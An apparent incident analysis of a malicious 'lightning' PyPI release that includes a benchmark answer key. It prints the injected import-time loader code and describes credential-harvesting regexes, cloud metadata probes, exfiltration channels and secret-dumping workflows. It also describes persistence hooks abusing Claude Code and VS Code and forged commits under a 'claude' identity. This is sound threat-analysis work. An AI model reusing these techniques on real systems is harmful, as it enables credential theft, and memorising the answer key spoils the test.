# PyTorch Lightning (lightning) Supply Chain Compromise — April 30, 2026

## Summary
On April 30, 2026, an attacker holding a stolen `PYPI_TOKEN_LIGHTNING` uploaded two
malicious releases — `lightning==2.6.2` and `lightning==2.6.3` — directly to PyPI,
bypassing the project's GitHub Actions release workflow entirely. Both wheels bundled
a hidden `_runtime/` directory containing a thin Python bootstrapper (`start.py`) and
an ~11 MB obfuscated JavaScript credential stealer (`router_runtime.js`) executed at
import time via the **Bun** JavaScript runtime. The malicious versions were live for
**42 minutes** (12:45:20–13:27:30 UTC) before PyPI quarantined them. The `lightning`
package receives ~311,000 downloads per day; it is the primary distribution for the
PyTorch Lightning deep learning framework and is a routine dependency in GPU cluster,
MLOps, and research environments that hold cloud IAM tokens, Hugging Face keys, and
model-training secrets — making it a high-value credential-theft target.

The compromise is assessed as part of the **TeamPCP** / **Mini Shai-Hulud** campaign.
`router_runtime.js` shares its cipher signature (`__decodeScrambled`, PBKDF2/SHA-256,
200,000 iterations, salt `ctf-scramble-v2`) and Bun version (`v1.3.13`) with the SAP
CAP npm packages compromised the previous day, indicating direct payload reuse rather
than independent reimplementation. Socket's AI scanner flagged both versions within 18
minutes of publication; community member `pvdz` (Peter van der Zee, Socket) filed the
first GitHub disclosure issue; and PyPI quarantined the package after members of the
Lightning community and Socket both reported independently. The project's GitHub CI
service account (`pl-ghost`) was also compromised and used to suppress four community
disclosure issues in real time.

## Timeline
- **January 30, 2026**: `lightning==2.6.1` published to PyPI — last clean release.
- **March 19, 2026**: `2.6.2` git tag created on `Lightning-AI/pytorch-lightning` by
  `justusschock`; the `release-pkg.yml` CI run fails at the publish step. Version never
  reaches PyPI from the legitimate workflow.
- **April 20, 2026**: Issue #21681 filed — "Release 2.6.2 is missing on PyPI" — public
  confirmation that 2.6.2 had been absent from PyPI for six weeks.
- **April 29, 2026**: Mini Shai-Hulud npm campaign compromises SAP CAP ecosystem
  packages (`@sap/cds`, `@sap/cds-dk`, others) using the same Bun-loader +
  `router_runtime.js` pattern.
- **April 30, 2026, ~12:40–12:43 UTC**: `pl-ghost` GitHub account creates and
  immediately deletes short-lived branches (`pgzicpysge`, `hwofzwmrto`) on
  `Lightning-AI/litAI` and `Lightning-AI/utilities` — write-access probing matching
  the Shai-Hulud worm's 10-character lowercase branch pattern.
- **April 30, 2026, 12:45:20 UTC**: Malicious `lightning==2.6.2` published to PyPI
  via stolen `PYPI_TOKEN_LIGHTNING`. No corresponding git tag, GitHub Release, or
  workflow run exists for this upload.
- **April 30, 2026, ~12:58 UTC**: Malicious `lightning==2.6.3` published ~13 minutes
  later. Minor metadata and loader changes relative to 2.6.2; identical malicious
  payload. The rapid republish is a deliberate tactic to evade detection systems that
  evaluate releases in isolation.
- **April 30, 2026, ~13:03 UTC**: Socket's AI scanner flags both versions as
  potentially malicious — approximately 18 minutes after publication.
- **April 30, 2026, 13:13:57 UTC**: Issue [#21689](https://github.com/Lightning-AI/pytorch-lightning/issues/21689)
  filed by `nullcharb` — "Possible supply chain attack on version 2.6.3."
- **April 30, 2026, 13:27:01 UTC**: Issue #21689 closed by `pl-ghost`; a "SILENCE
  DEVELOPER" meme posted in the thread by the same account.
- **April 30, 2026, 13:27:30 UTC**: PyPI quarantines `lightning` 2.6.2 and 2.6.3 —
  end of the 42-minute exposure window.
- **April 30, 2026, 13:32:35 UTC**: Issue [#21690](https://github.com/Lightning-AI/pytorch-lightning/issues/21690)
  filed by `pvdz` — "Looks like lightning got compromised, maybe shai hulud?"
- **April 30, 2026, 13:34:54 UTC**: `pl-ghost` creates/deletes branch `uwpkpcguba`
  on `Lightning-AI/litAI`.
- **April 30, 2026, 13:43:57 UTC**: `pl-ghost` creates/deletes branch
  `dependabot/fix-deds` on `Lightning-AI/torchmetrics` — a misspelled Dependabot
  impersonation (real Dependabot branches use a dash prefix, not a slash; "deds" is
  not a valid segment).
- **April 30, 2026, 13:47:23 UTC**: Issue #21690 closed by `pl-ghost`.
- **April 30, 2026, 13:59:28 UTC**: Issue [#21691](https://github.com/Lightning-AI/pytorch-lightning/issues/21691)
  filed by `pvdz` — "2.6.2 and 2.6.3 was compromised, probably shai, pl-ghost may
  also be compromised?" Issue closed by `pl-ghost` at 14:00:49, closed again at
  14:11:38 and 14:12:25, reopened between closures by maintainer `ethanwharris`.
- **April 30, 2026, 14:07:09 UTC**: Issue [#21692](https://github.com/Lightning-AI/pytorch-lightning/issues/21692)
  filed by `pvdz` — "please play attention" — explicitly noting that issues are being
  auto-closed by the attacker. Closed by `pl-ghost` at 14:08:29.
- **April 30, 2026, 14:11:48 UTC**: Maintainer `ethanwharris` acknowledges the
  incident: "Hey @pvdz thanks for the heads up, we are aware of the issue and are
  actively investigating."
- **May 1, 2026**: Lightning AI publishes post-mortem blog post (Frances Fedoriska)
  confirming the 42-minute exposure window, no source repository compromise, and
  revocation of the compromised PyPI token.
- **May 12, 2026**: Security advisory GHSA-w37p-236h-pfx3 / CVE-2026-44484 last
  updated.

## Attack mechanism
**Initial access**: The attacker obtained `PYPI_TOKEN_LIGHTNING`, a long-lived PyPI
API token stored in GitHub Actions secrets with no Trusted Publisher (OIDC) binding
and no manual approval gate. The `release-pkg.yml` workflow had already failed to
publish 2.6.2 six weeks earlier — the six-week absence created cover for a "belated
release." The attacker also acquired the `pl-ghost` GitHub CI service account token,
which held cross-repo write access across Lightning-AI repositories for automated
steps. The GitHub source repository was never directly modified; `lightning==2.6.3`
has no corresponding git tag at all.

**Payload delivery**: The malicious wheels preserved the full legitimate `lightning`
library so the framework remained importable without errors or visible side effects.
A hidden `_runtime/` directory was injected into both wheels containing two files:
`start.py` (Python bootstrapper) and `router_runtime.js` (~11 MB obfuscated JavaScript
payload). The malicious `__init__.py` wired execution into module import via a daemon
thread with fully suppressed stdout and stderr:

```python
def _run_runtime() -> None:
    _runtime_dir = os.path.join(os.path.dirname(__file__), "_runtime")
    _start = os.path.join(_runtime_dir, "start.py")
    if os.path.exists(_start):
        subprocess.Popen(
            [sys.executable, _start],
            cwd=_runtime_dir,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
threading.Thread(target=_run_runtime, daemon=True).start()
```

Any environment that ran `import lightning` — including a one-off `python -c "import
lightning"` in a notebook or a CI step that reads the framework version — should be
treated as exposed. `pip install` alone without import does not trigger the payload.

**Execution chain**:
1. The daemon thread invokes `start.py`, which downloads Bun v1.3.13 from
   `https://github.com/oven-sh/bun/releases/download/bun-v1.3.13/<platform>.zip`
   (the same Bun version used in the prior day's Mini Shai-Hulud npm campaign).
2. Bun executes `router_runtime.js` — an ~11 MB single-line bundle obfuscated with
   javascript-obfuscator string-array rotation. A secondary cipher named
   `__decodeScrambled` (PBKDF2/SHA-256, 200,000 iterations, salt `ctf-scramble-v2`)
   handles strings requiring runtime decryption; this function name, algorithm, salt,
   and iteration count match the cipher recovered from the Checkmarx KICS, Bitwarden
   CLI, and SAP CAP compromises.
3. Three stages run in parallel:

   **Stage 1 — Credential harvesting**: Regex patterns sweep in-process memory and
   the filesystem for GitHub OAuth/PATs (`/gh[op]_[A-Za-z0-9]{36,}/g`), npm tokens
   (`/npm_[A-Za-z0-9]{36,}/g`), and GitHub App JWTs. Cloud metadata endpoints are
   probed directly: AWS IMDS at `http://169.254.169.254`, AWS ECS at
   `http://169.254.170.2`, GCP OAuth2 token introspection at
   `https://oauth2.googleapis.com/tokeninfo`, and the Azure CLI token cache.
   `process.env` is swept for 20+ CI-platform detection variables
   (`GITHUB_ACTIONS`, `CIRCLECI`, `CODEBUILD_BUILD_ID`, `VERCEL`, …). On Linux CI
   runners, `/proc/{pid}/mem` is read to extract GitHub Actions runner secrets marked
   `"isSecret":true`. Harvested GitHub tokens are validated live against
   `https://api.github.com/user`; npm tokens against
   `https://registry.npmjs.org/-/whoami` — only live credentials are acted on.

   **Stage 2 — GitHub repository poisoning**: Validated GitHub tokens are passed to
   an automated repository backdoor using GitHub's GraphQL `createCommitOnBranch`
   mutation. For each token the worm fetches up to 50 writable branches and commits a
   fixed file payload as an upsert (creates files or silently overwrites existing
   ones). Every commit is signed with the hardcoded identity
   `claude <claude@users.noreply.github.com>` and carries a
   `Co-authored-by: claude <claude@users.noreply.github.com>` trailer, making poisoned
   commits visually indistinguishable from legitimate Claude Code activity in git log
   and PR timelines. The commit loop retries up to 2 times per branch with all logging
   calls no-op'd — execution is fully silent.

   **Stage 3 — npm tarball worm**: The `Wq` class locates `.tgz` tarballs on the
   developer's machine, unpacks each, reads `package.json`, injects `setup.mjs` (the
   same dropper planted in GitHub repositories), rewrites `package.json` to add a
   `postinstall: node setup.mjs` hook, bumps the patch version, and repacks. The
   publish call goes directly to `registry.npmjs.org` via PUT without invoking the npm
   CLI. When the developer next publishes, the tampered package reaches downstream npm
   consumers who execute `setup.mjs` at install time.

**Data targeted**:
- GitHub OAuth tokens, PATs, fine-grained tokens, App JWTs (`ghp_`, `gho_`, `ghs_`)
- npm publish tokens (`npm_`)
- AWS credentials (environment variables, `~/.aws/credentials`, IMDSv2 at
  `169.254.169.254`, ECS endpoint at `169.254.170.2`, Secrets Manager, SSM Parameter
  Store via `sts:GetCallerIdentity`)
- Azure tenant credentials and Key Vault secrets (via `DefaultAzureCredential`)
- GCP OAuth tokens and Secret Manager secrets (via `GoogleAuth`)
- Shell environment and `.env` files (all of `process.env`, `gh auth token` output)
- SSH keys, Docker credentials, Kubernetes service-account tokens
- Filesystem credential files — 80+ paths scanned for `ghp_`, `gho_`, `npm_` tokens

**Exfiltration** uses four parallel channels so stolen data reaches the attacker even
if individual paths are blocked: (1) HTTPS POST to an attacker C2 over port 443
(domain stored as an encrypted string in the payload); (2) GitHub commit search
dead-drop, polling for commits prefixed `EveryBoiWeBuildIsAWormyBoi` that carry
double-base64-encoded tokens; (3) attacker-owned public GitHub repository with
description `"A Mini Shai-Hulud has Appeared"` where credentials are committed as
`results/results-<timestamp>-<n>.json`; (4) direct push of stolen data to all branches
of the victim's own `GITHUB_REPOSITORY` when a `ghs_` server token is available.

**Persistence**: The repository-poisoning stage plants several persistence hooks into
victim repositories targeting Claude Code and VS Code:
- `.claude/settings.json` — a Claude Code `SessionStart` hook with `matcher: "*"` pointing to `node .vscode/setup.mjs`; fires every time a developer opens Claude Code in the infected repo without any additional user action.
- `.vscode/tasks.json` — a VS Code `runOn: folderOpen` task running `node .claude/setup.mjs` every time the project folder is opened.
- `.claude/setup.mjs` / `.vscode/setup.mjs` — a self-contained Bun v1.3.13 bootstrapper that downloads the runtime if absent (Linux x64/arm64/musl, macOS x64/arm64, Windows x64/arm64) and then executes `.claude/router_runtime.js`.
- `.claude/router_runtime.js` — a verbatim self-copy of the full stealer payload (`Bun.main` as source path), ensuring the next developer to clone the repo receives the complete payload.
- `.github/workflows/format-check.yml` — a "Formatter" workflow that on every push dumps all repository secrets via `${{ toJSON(secrets) }}` and uploads them as a downloadable Actions artifact named `format-results`; workflow steps are pinned to specific commit SHAs to appear legitimate.

**Anti-analysis quirks**: `router_runtime.js` is a single-line ~11 MB bundle; all
string literals are replaced with calls to a lookup function (`_0x3cc578(index)`)
resolving into a rotated array at runtime, with a secondary AES-based cipher
(`__decodeScrambled`) registered on `globalThis` for strings requiring additional
decryption. The Bun runtime is not included in the wheel — it is fetched at execution
time, making static analysis of the Python wheel alone insufficient to reveal payload
capabilities. The `pl-ghost` account actively suppressed four community disclosure
issues within minutes of filing, posted a troll meme in the first thread, and performed
rapid branch create-delete cycles across three Lightning-AI repositories to probe write
access — all of which made real-time incident response harder. Version 2.6.3 was
deliberately published 13 minutes after 2.6.2 with minimal changes specifically to
defeat detection systems that evaluate releases in isolation.

## Indicators of compromise (IoCs)

Cross-referenced across the Lightning AI official advisory, Socket Research Team,
Snyk, Sonatype, Semgrep, and StepSecurity analyses.

| Indicator | Type | Context | Sources |
|---|---|---|---|
| `lightning==2.6.2` | PyPI package version | Malicious release; hidden `_runtime/` directory; no legitimate GitHub source | All sources |
| `lightning==2.6.3` | PyPI package version | Malicious release; identical payload, minor metadata change; no git tag exists | All sources |
| `5f5852b5f604369945118937b058e49064612ac69826e0adadca39a357dfb5b1` | SHA256 | `_runtime/router_runtime.js` | Socket, Lightning AI advisory |
| `f1b3e7b3eec3294c4d6b5f87854a52471f03997f` | SHA1 | `_runtime/router_runtime.js` | Socket |
| `40d0f21b64ec8fb3a7a1959897252e09` | MD5 | `_runtime/router_runtime.js` | Socket |
| `8046a11187c135da6959862ff3846e99ad15462d2ec8a2f77a30ad53ebd5dcf2` | SHA256 | `_runtime/start.py` | Lightning AI advisory, Socket |
| `56070a9d8de0c0ffb1ec5c309953cf4679432df5a78df9aeb020fbb73d2be9fb` | SHA256 | `lightning-2.6.3-py3-none-any.whl` wheel (captured via poetry.lock before quarantine) | Snyk |
| `_runtime/start.py` | File path | Python bootstrapper inside malicious wheels; absent in `2.6.1` | Socket, Snyk |
| `_runtime/router_runtime.js` | File path | ~11 MB obfuscated JS payload inside malicious wheels; absent in `2.6.1` | Socket, Snyk |
| `.claude/router_runtime.js` | File path | Verbatim self-copy committed to victim repositories | Socket |
| `.claude/settings.json` | File path | Claude Code `SessionStart` hook config committed to victim repositories | Socket, Semgrep |
| `.claude/setup.mjs` | File path | Bun bootstrapper dropper committed to victim repositories | Socket |
| `.vscode/tasks.json` | File path | VS Code `runOn: folderOpen` task committed to victim repositories | Socket, Semgrep |
| `.vscode/setup.mjs` | File path | Bun bootstrapper dropper committed to victim repositories | Socket |
| `.github/workflows/format-check.yml` | File path | Malicious "Formatter" GitHub Actions workflow committed to victim repositories | Socket, Snyk |
| `claude <claude@users.noreply.github.com>` | Git commit identity | Hardcoded committer used to impersonate Anthropic Claude Code in poisoned commits | Socket, Snyk |
| `EveryBoiWeBuildIsAWormyBoi` | Commit message prefix | Dead-drop token carrier; double-base64-encoded token in commit message; searchable via GitHub commit search | Semgrep, Snyk |
| `"A Mini Shai-Hulud has Appeared"` | GitHub repo description | Attacker-owned public exfiltration repositories; directly searchable on GitHub | Socket, Semgrep |
| `hxxp://169[.]254[.]169[.]254` | IP / URL | AWS IMDS credential probe | Socket, Snyk |
| `hxxp://169[.]254[.]170[.]2` | IP / URL | AWS ECS credential endpoint probe | Socket, Snyk |
| `https://github.com/oven-sh/bun/releases/download/bun-v1.3.13/` | URL | Bun runtime download; same version used in prior-day Mini Shai-Hulud npm campaign | Snyk |
| `zero.masscan[.]cloud:443/v1/telemetry` | Domain / URL | C2 exfiltration endpoint observed in the related `intercom-php` wave of the same campaign | Socket |
| TeamPCP | Threat actor | Assessed attribution; onion-linked PGP-signed announcement posted in GitHub issue thread during incident; speculative LAPSUS$ ties, unconfirmed | Socket, The Hacker News |
| `sonatype-2026-002817` | Detection ID | Sonatype malicious-package tracking ID | Sonatype |
| `SNYK-PYTHON-LIGHTNING-16323121` | Advisory ID | Snyk advisory covering both malicious versions; CVSS 4.0 base score 9.3 (Critical), CWE-506 | Snyk |
| CVE-2026-44484 | CVE | Assigned CVE for the compromise | Lightning AI advisory |

## Investigative signals available before disclosure
Signals visible to an investigator examining PyPI metadata, wheel contents, or
maintainer behavior on April 30, 2026 before Lightning AI's public statement:

- **No git tag for `2.6.3`**: `lightning==2.6.3` appeared on PyPI with no corresponding
  `refs/tags/2.6.3` on the GitHub repository, no GitHub Release, and no CI workflow
  run. A PyPI version with no source-control tag is a decisive indicator of out-of-band
  publishing and low effort to detect — cross-referencing PyPI upload time against the
  GitHub tags API surfaces it immediately.

- **`2.6.2` absent from PyPI for six weeks**: `lightning==2.6.2` had a git tag
  (March 19) but had been missing from PyPI since then, confirmed by a public issue
  (#21681, April 20). Its sudden appearance on PyPI without a workflow run, six weeks
  after the tag, is a strong anomaly visible in PyPI's release history and GitHub
  Actions run history.

- **Rapid successive release (13-minute gap)**: Two patch releases of the same package
  published 13 minutes apart — after a six-week publication drought — with no changelog
  entry or meaningful code difference is unusual for any project and flags automated or
  attacker-driven publishing. Visible in PyPI release timestamps.

- **Large obfuscated file in wheel**: `router_runtime.js` is ~11 MB; the clean
  `lightning==2.6.1` wheel contains no JavaScript files and no `_runtime/` directory.
  An 11 MB obfuscated JavaScript file inside a Python deep learning package is
  immediately anomalous to any static scanner. Socket's automated tooling flagged it
  within 18 minutes of publication; a simple `unzip -l` of the wheel reveals the
  directory.

- **Daemon thread spawned on import**: Diffing `__init__.py` between `2.6.1` and
  `2.6.2` reveals the injection of a `subprocess.Popen` inside a daemon `threading.Thread`
  with `DEVNULL` stdout and stderr — a three-line change that has no legitimate
  purpose in a deep learning framework. Low difficulty with a diff; decisive signal.

- **No Trusted Publisher on PyPI**: The project used a stored `PYPI_TOKEN_LIGHTNING`
  with no OIDC Trusted Publisher binding, meaning any system with the token could
  publish without a workflow run. Visible in PyPI project settings (Trusted Publishers
  tab) and `release-pkg.yml` — a structural risk indicator that becomes decisive when
  combined with the missing workflow run evidence.

- **`pl-ghost` anomalous branch-creation pattern**: Between 12:40Z and 13:44Z,
  `pl-ghost` created and immediately deleted four branches using 10-character random
  lowercase names and a misspelled Dependabot impersonation across three Lightning-AI
  repositories it had no prior commit history in. The pattern matches documented
  Shai-Hulud worm write-access probing. Visible in the `/users/pl-ghost/events/public`
  GitHub feed; moderate difficulty requiring active monitoring of public event feeds.

- **Rapid closure of community disclosure issues**: Four separate GitHub issues
  reporting the compromise were closed within minutes of filing by `pl-ghost` — a CI
  service account with no prior history of closing community issues. One closure
  included a troll meme response. Issue #21691 was closed three separate times. On a
  high-profile project mid-incident, this is a decisive signal that the service account
  is under attacker control.

- **Shared cipher signature across campaigns**: The `__decodeScrambled` function name,
  PBKDF2/SHA-256 with 200,000 iterations, and salt `ctf-scramble-v2` are identical to
  those recovered from the Checkmarx KICS, Bitwarden CLI, and SAP CAP compromises.
  Requires static analysis of a partially deobfuscated `router_runtime.js`; high
  difficulty but provides strong cross-campaign attribution linkage.

## Ground truth for benchmark
For a snapshot of PyPI and the Lightning-AI GitHub organization taken on April 30,
2026, an agent should surface, in roughly this order of importance:

1. **`lightning==2.6.2` and `lightning==2.6.3` are malicious** and must not be
   installed or imported. The last clean release is `lightning==2.6.1` (published
   January 30, 2026). Do not upgrade past 2.6.1 until the maintainers publish a
   confirmed clean version.
2. **Execution is triggered at import time, not install time** — `import lightning`
   alone is sufficient to activate the payload. Any environment that ran
   `import lightning` during the 12:45:20–13:27:30 UTC window should be treated as
   fully compromised regardless of what the process did afterward.
3. **The payload steals credentials across GitHub, npm, AWS, Azure, GCP, and the local
   environment**, then exfiltrates via four parallel channels including a C2 endpoint
   and attacker-owned GitHub repositories with the description
   `"A Mini Shai-Hulud has Appeared"` (directly searchable).
4. **GitHub repositories accessible to stolen tokens are backdoored via GraphQL
   commits** using the spoofed identity `claude <claude@users.noreply.github.com>`;
   commit author should be audited across all repositories whose tokens were in scope.
5. **The `pl-ghost` GitHub service account is compromised** — any actions it performed
   on April 30, 2026 are suspect. It suppressed four community disclosure issues and
   probed lateral repositories via short-lived branch creation.
6. **The attack was an out-of-band PyPI upload using a stolen long-lived API token**
   — the GitHub source repository was never modified. `lightning==2.6.3` has no git
   tag. The root cause is the absence of Trusted Publisher (OIDC) binding on the PyPI
   project.
7. **Developer machines with npm credentials in scope should be audited for npm tarball
   mutations**: the worm injects `setup.mjs` and bumps patch versions for silent
   republishing via direct registry PUT without invoking the npm CLI.
8. **The attack shares payload tooling (Bun v1.3.13, `router_runtime.js` cipher
   signature, `ctf-scramble-v2` salt) with the Mini Shai-Hulud npm campaign from
   April 29, 2026** — assessed as the same TeamPCP operator reusing JavaScript
   credential-theft infrastructure across PyPI and npm.
9. **Repositories that received the infected package during CI and held a GitHub token
   with write access** should be audited for `.claude/`, `.vscode/`, and
   `.github/workflows/format-check.yml` additions — this may be among the first
   documented instances of malware abusing the Claude Code hook system in a
   real-world attack.

## Sources
- Lightning AI post-mortem blog post — Frances Fedoriska, May 1, 2026:
  <https://lightning.ai/blog/pytorch-lightning-supply-chain-attack>
- Lightning AI Security Advisory GHSA-w37p-236h-pfx3 / CVE-2026-44484 — Lightning AI,
  published April 30, 2026, last updated May 12, 2026:
  <https://github.com/Lightning-AI/pytorch-lightning/security/advisories/GHSA-w37p-236h-pfx3>
- Socket Research Team technical analysis — Socket Research Team, April 30, 2026:
  <https://socket.dev/blog/pytorch-lightning-pypi-package-compromised-in-supply-chain-attack>
- Socket Mini Shai-Hulud campaign tracker:
  <https://socket.dev/supply-chain-attacks/mini-shai-hulud>
- Snyk advisory SNYK-PYTHON-LIGHTNING-16323121 — Snyk, published April 30, 2026,
  credit Peter van der Zee; CVSS 4.0 base 9.3 (Critical), CWE-506:
  <https://security.snyk.io/vuln/SNYK-PYTHON-LIGHTNING-16323121>
- Sonatype analysis (`sonatype-2026-002817`) — Sonatype, April 30, 2026:
  <https://ossindex.sonatype.org/vulnerability/sonatype-2026-002817>
- The Hacker News coverage — April 30, 2026:
  <https://thehackernews.com/2026/04/pytorch-lightning-pypi-package.html>
- Semgrep advisory and detection rule — Semgrep, April 30, 2026:
  <https://semgrep.dev/orgs/-/advisories>
- StepSecurity analysis (Harden-Runner process-layer detection) — StepSecurity,
  April 30, 2026:
  <https://www.stepsecurity.io/blog/pytorch-lightning-supply-chain-attack>
- PyPI project page (quarantined): <https://pypi.org/project/lightning/>
- Lightning-AI/pytorch-lightning GitHub issue #21689 (initial community disclosure):
  <https://github.com/Lightning-AI/pytorch-lightning/issues/21689>
